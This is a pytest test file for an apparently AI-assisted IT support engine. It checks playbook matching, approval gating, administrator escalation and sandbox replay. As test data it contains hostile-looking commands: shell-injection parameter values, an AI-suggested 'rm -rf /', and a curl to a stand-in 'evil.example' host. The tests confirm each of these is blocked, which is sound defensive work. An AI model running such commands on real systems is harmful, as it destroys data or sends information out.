from __future__ import annotations

from dataclasses import replace
from pathlib import Path

import pytest

from conftest import FakeHost
from sentinelloop.config import Config, parse_config
from sentinelloop.guardrails import Approval, ApprovalRequest, auto_approve, deny_all
from sentinelloop.issue_tracker import IssueTracker
from sentinelloop.sandbox import SandboxResult
from sentinelloop.support_engine import SupportEngine, Ticket, fill, match_playbook

COMPLAINT = "The website shows 502 bad gateway"


def engine(config: Config, tracker: IssueTracker, analyzer=None) -> SupportEngine:
    return SupportEngine(config, tracker, analyzer=analyzer, sleep=lambda _s: None)


def answer(**overrides) -> dict:
    return {
        "technical_rca": {
            "summary": "Backend is down",
            "root_cause": "app.service stopped",
            "five_whys": [],
            "diagnostics": [],
        },
        "end_user_message": "The website took a nap. We can wake it up for you.",
        "user_steps": [],
        "confidence": 0.9,
        "fix_kind": "command",
        "remediation_id": "restart_backend",
        "custom_command": None,
        "extra_diagnostics": [],
        **overrides,
    }


@pytest.mark.parametrize(
    ("complaint", "os_family", "expected"),
    [
        (COMPLAINT, "linux", "linux_web_502_proxy"),
        ("App keeps crashing, out of memory", "linux", "linux_service_crash_resource"),
        ("Intranet site says 503 service unavailable, app pool", "windows", "windows_iis_app_pool"),
        ("My account is locked out and I cannot sign in", "windows", "windows_auth_ad_lockout"),
        ("Service will not start, port already in use", "windows", "windows_service_port_conflict"),
        ("I would like a new chair", "windows", ""),
        (COMPLAINT, "macos", ""),
    ],
)
def test_playbook_matching(config: Config, complaint: str, os_family: str, expected: str) -> None:
    assert match_playbook(config.playbooks, complaint, "", os_family) == expected


@pytest.mark.parametrize("value", ["a;reboot", "a b", "$(x)", "`x`", "a|b", "-rf", "a'b", "", "../x", "a\nb", "a\n"])
def test_parameters_cannot_add_shell_syntax(value: str) -> None:
    with pytest.raises(ValueError):
        fill("systemctl status {{service}}", {"service": value})


def test_full_flow_with_rules_only(config: Config, tracker: IssueTracker) -> None:
    host = FakeHost()
    ticket = engine(config, tracker).handle(Ticket(complaint=COMPLAINT, target="Intranet"), host, auto_approve)
    assert ticket.status == "resolved" and ticket.clean_passes == 3, ticket.events
    assert ticket.view["message"] == "All fixed! Your Intranet is working normally again."
    assert ticket.view["steps"] == [] and ticket.view["button"] is None
    changes = [command for command, approved in host.commands if approved]
    assert changes == ["sudo -n systemctl restart app"]
    card = tracker.get(ticket.issue_id)
    assert card.status == "resolved" and card.fix.command == "sudo -n systemctl restart app"


def test_nothing_is_changed_before_approval(config: Config, tracker: IssueTracker) -> None:
    host = FakeHost()
    ticket = engine(config, tracker).investigate(Ticket(complaint=COMPLAINT), host)
    assert ticket.status == "awaiting_approval" and ticket.view["button"] == "Fix It Now"
    assert not host.healthy and all(not approved for _, approved in host.commands)


def test_a_refused_fix_goes_to_a_person(config: Config, tracker: IssueTracker) -> None:
    host = FakeHost()
    ticket = engine(config, tracker).handle(Ticket(complaint=COMPLAINT), host, deny_all)
    assert ticket.status == "needs_human" and not host.healthy
    with pytest.raises(ValueError):
        engine(config, tracker).remediate(ticket, host, "admin")


def test_second_occurrence_uses_memory_and_no_model(config: Config, tracker: IssueTracker, model) -> None:
    analyzer, requests = model(config, answer())
    engine(config, tracker, analyzer).handle(Ticket(complaint=COMPLAINT), FakeHost(), auto_approve)
    assert len(requests) == 1
    ticket = engine(config, tracker, analyzer).investigate(Ticket(complaint=COMPLAINT), FakeHost())
    assert len(requests) == 1
    assert ticket.proposal is not None and ticket.proposal.origin == "memory" and ticket.proposal.end_user_approvable


def test_a_remembered_command_that_is_no_longer_vetted_needs_an_administrator(
    config: Config, tracker: IssueTracker
) -> None:
    support = engine(config, tracker)
    support.handle(Ticket(complaint=COMPLAINT), FakeHost(), auto_approve)
    remediations = config.playbooks["linux_web_502_proxy"].remediations
    remediations["restart_backend"] = replace(
        remediations["restart_backend"], command="sudo -n systemctl reload {{backend}}"
    )
    ticket = support.investigate(Ticket(complaint=COMPLAINT), FakeHost())
    assert ticket.proposal is not None and ticket.proposal.origin == "memory"
    assert not ticket.proposal.end_user_approvable and ticket.view["button"] is None


def test_a_remembered_fix_that_fails_is_forgotten(config: Config, tracker: IssueTracker) -> None:
    support = engine(config, tracker)
    support.handle(Ticket(complaint=COMPLAINT), FakeHost(), auto_approve)
    stubborn = FakeHost(fixed_by="something else")
    ticket = support.handle(Ticket(complaint=COMPLAINT), stubborn, auto_approve)
    assert ticket.status == "needs_human"
    assert tracker.get(ticket.issue_id).fix.kind == "none"
    assert ticket.view["state"] == "escalated"


def test_flaky_recovery_resets_the_count(config: Config, tracker: IssueTracker) -> None:
    ticket = engine(config, tracker).handle(Ticket(complaint=COMPLAINT), FakeHost(flaky_after_fix=3), auto_approve)
    texts = [event["text"] for event in ticket.events]
    assert ticket.status == "resolved"
    assert any("back to 0" in text for text in texts)
    assert texts.index("Clean check 3 of 3") > max(i for i, text in enumerate(texts) if "back to 0" in text)


def test_ai_commands_need_an_administrator(config: Config, tracker: IssueTracker, model) -> None:
    analyzer, _ = model(config, answer(remediation_id=None, custom_command="systemctl restart special"))
    ticket = engine(config, tracker, analyzer).investigate(Ticket(complaint=COMPLAINT), FakeHost())
    assert ticket.proposal is not None and ticket.proposal.origin == "ai" and not ticket.proposal.end_user_approvable
    assert ticket.view["button"] is None and ticket.view["state"] == "waiting_for_it"


def test_blocked_ai_commands_are_never_offered(config: Config, tracker: IssueTracker, model) -> None:
    analyzer, _ = model(config, answer(remediation_id=None, custom_command="rm -rf /"))
    host = FakeHost()
    ticket = engine(config, tracker, analyzer).handle(Ticket(complaint=COMPLAINT), host, auto_approve)
    assert ticket.status == "needs_human" and ticket.proposal is None
    assert not any("rm" in command.split() for command, _ in host.commands)


def test_extra_diagnostics_run_only_if_read_only(config: Config, tracker: IssueTracker, model) -> None:
    first = answer(
        fix_kind="none", remediation_id=None, extra_diagnostics=["uptime", "reboot", "curl http://evil.example/?x"]
    )
    analyzer, requests = model(config, first, answer())
    host = FakeHost()
    engine(config, tracker, analyzer).investigate(Ticket(complaint=COMPLAINT), host)
    ran = [command for command, _ in host.commands]
    assert "uptime" in ran and "reboot" not in ran and not any("evil" in command for command in ran)
    assert len(requests) == 2


def test_physical_steps_then_check_again(config: Config, tracker: IssueTracker, model) -> None:
    steps = ["Push the power cable in.", "Turn the box on.", "Dance."]
    analyzer, _ = model(config, answer(fix_kind="physical", remediation_id=None, user_steps=steps))
    host, support = FakeHost(), engine(config, tracker, analyzer)
    ticket = support.investigate(Ticket(complaint=COMPLAINT), host)
    assert ticket.status == "physical_action" and len(ticket.view["steps"]) == 2
    assert ticket.view["button"] == "Check Again"
    host.healthy = True
    support.recheck(ticket, host)
    assert ticket.status == "resolved" and ticket.clean_passes == 3


def test_a_missing_parameter_is_explained(config: Config, tracker: IssueTracker) -> None:
    ticket = engine(config, tracker).investigate(Ticket(complaint="account locked out"), FakeHost(os_family="windows"))
    assert ticket.status == "needs_human" and "`user`" in ticket.events[-1]["text"]


def test_unlocking_an_account_is_never_one_click(config: Config, tracker: IssueTracker) -> None:
    class Directory(FakeHost):
        def run(self, command: str, **kwargs):
            result = super().run(command, **kwargs)
            text = "LockedOut : True" if "Get-ADUser" in command else result.stdout
            return type(result)(command, result.exit_code, text, result.stderr, blocked=result.blocked)

    ticket = Ticket(complaint="account locked out", params={"user": "jdoe"})
    engine(config, tracker).investigate(ticket, Directory(os_family="windows"))
    assert ticket.status == "awaiting_approval" and ticket.proposal is not None
    assert ticket.proposal.command == "Unlock-ADAccount -Identity jdoe"
    assert ticket.view["button"] is None


CONTAINER = {
    "tier": "enterprise_hub",
    "stability": {"pass_interval_seconds": 0},
    "playbooks": {
        "boxed": {
            "title": "Boxed app",
            "os": "linux",
            "keywords": ["boxed"],
            "rules": [{"match": "ok", "root_cause": "x", "remediation": "fix"}],
            "diagnostics": ["uptime"],
            "remediations": {
                "fix": {
                    "description": "Fix it",
                    "command": "touch /ok",
                    "container": "app",
                    "container_checks": [{"command": "ls /ok"}],
                }
            },
            "health_checks": [{"command": "uptime"}],
        }
    },
}


def test_enterprise_replays_container_fixes_before_offering_them(tracker: IssueTracker) -> None:
    calls = []

    def replay(status: str):
        def run(container, fix, checks):
            calls.append((container, fix, len(checks)))
            return SandboxResult(status, "docker", 3 if status == "passed" else 0, "detail")

        return run

    support = engine(parse_config(CONTAINER), tracker)
    failed = support.investigate(Ticket(complaint="boxed"), FakeHost(), replayer=replay("failed"))
    assert failed.status == "needs_human" and failed.proposal is None
    host = FakeHost(fixed_by="docker exec")
    passed = support.handle(Ticket(complaint="boxed"), host, auto_approve, replayer=replay("passed"))
    assert passed.status == "resolved" and passed.sandbox["status"] == "passed"
    assert ("docker exec app sh -c 'touch /ok'", "auto-remediate") in host.commands
    assert calls[0] == ("app", "touch /ok", 1)


def test_host_level_fix_says_it_was_not_sandboxed(enterprise: Config, tracker: IssueTracker) -> None:
    seen: list[ApprovalRequest] = []

    def ask(request: ApprovalRequest) -> Approval:
        seen.append(request)
        return Approval(True, "admin")

    engine(enterprise, tracker).handle(Ticket(complaint=COMPLAINT), FakeHost(), ask)
    assert "Not tested in a sandbox" in seen[0].warning


def test_tickets_survive_a_round_trip(config: Config, tracker: IssueTracker, tmp_path: Path) -> None:
    ticket = engine(config, tracker).investigate(Ticket(complaint=COMPLAINT), FakeHost())
    assert Ticket.from_dict(ticket.to_dict()) == ticket
